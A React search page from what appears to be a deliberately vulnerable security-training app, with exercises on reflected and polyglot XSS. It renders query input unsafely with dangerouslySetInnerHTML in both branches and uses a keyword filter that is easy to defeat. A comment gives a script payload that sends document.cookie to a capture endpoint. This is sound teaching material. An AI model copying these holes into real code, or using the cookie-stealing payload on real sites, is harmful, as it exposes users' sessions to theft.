import { useEffect, useState } from 'react'
import { useLocation, useNavigate } from 'react-router-dom'
import { api } from '../api'
import { useVulnFlags } from '../VulnFlagsContext'

// Attack #1 (Reflected XSS): we send `q` to the backend, it echoes the same
// query back in its JSON response, and we render it into the page heading.
// Try: /search?q=<script>new Image().src='http://localhost:4000/capture?attack=reflected_xss&cookie='+document.cookie</script>
//
// Attack #18 (Polyglot XSS, bonus): the second box below applies a naive
// keyword filter before rendering. A payload that doesn't contain the
// literal text the filter blocks still gets through.
function useQueryParam(name) {
  const { search } = useLocation()
  return new URLSearchParams(search).get(name) || ''
}

function naiveFilter(input) {
  // VULNERABLE-by-design "security" feature: blocks the literal substring
  // "<script" (case-insensitive) and nothing else. Easy to defeat with
  // event handlers, javascript: URIs, SVG, etc.
  return input.replace(/<script/gi, '')
}

export default function SearchPage() {
  const navigate = useNavigate()
  const { isVulnerable } = useVulnFlags()
  const q = useQueryParam('q')
  const [queryBox, setQueryBox] = useState(q)
  const [results, setResults] = useState(null)
  const [echoed, setEchoed] = useState('')

  const [polyglotInput, setPolyglotInput] = useState('')
  const [polyglotOutput, setPolyglotOutput] = useState('')

  useEffect(() => {
    if (!q) {
      setResults(null)
      setEchoed('')
      return
    }
    api.search(q).then((data) => {
      setResults(data.results || [])
      setEchoed(data.query || '')
    })
  }, [q])

  function handleSearch(e) {
    e.preventDefault()
    navigate(`/search?q=${encodeURIComponent(queryBox)}`)
  }

  function handlePolyglotSubmit(e) {
    e.preventDefault()
    setPolyglotOutput(naiveFilter(polyglotInput))
  }

  const vulnerable = isVulnerable('reflected_xss')
  const polyglotVulnerable = isVulnerable('polyglot_xss')

  return (
    <div className="container">
      <h1>Search hotels</h1>
      <form onSubmit={handleSearch}>
        <input value={queryBox} onChange={(e) => setQueryBox(e.target.value)} placeholder="Search by city or hotel name" />
        <button type="submit">Search</button>
      </form>

      {echoed && (
        <div className="card">
          {vulnerable ? (
            <h3 dangerouslySetInnerHTML={{ __html: `Showing results for: ${echoed}` }} />
          ) : (
            // TODO(you): this is the fixed branch for Reflected XSS (#1).
            // Currently it falls back to the same unsafe render --
            // replace it with plain JSX text instead of dangerouslySetInnerHTML.
            <h3 dangerouslySetInnerHTML={{ __html: `Showing results for: ${echoed}` }} />
          )}
        </div>
      )}

      {results && results.length === 0 && <p className="muted">No hotels matched.</p>}
      {results && results.map((hotel) => (
        <div className="card" key={hotel.id}>
          <h4>{hotel.name}</h4>
          <p className="muted">{hotel.city}</p>
        </div>
      ))}

      <hr style={{ margin: '32px 0' }} />
      <h2>Bonus: Polyglot XSS (#18)</h2>
      <p className="muted">
        This box runs its input through a naive filter that only blocks the literal text <code>&lt;script</code>.
        Try an input that never contains that text but still executes.
      </p>
      <form onSubmit={handlePolyglotSubmit}>
        <input value={polyglotInput} onChange={(e) => setPolyglotInput(e.target.value)} placeholder="Try a filter-evading payload" />
        <button type="submit">Run through filter</button>
      </form>
      {polyglotOutput && (
        <div className="card">
          {polyglotVulnerable ? (
            <div dangerouslySetInnerHTML={{ __html: polyglotOutput }} />
          ) : (
            // TODO(you): the fix for #18 is the SAME fix as #1 -- context-aware
            // output encoding. If you fix the render here (plain text instead
            // of dangerouslySetInnerHTML), the keyword filter becomes irrelevant.
            <div dangerouslySetInnerHTML={{ __html: polyglotOutput }} />
          )}
        </div>
      )}
    </div>
  )
}
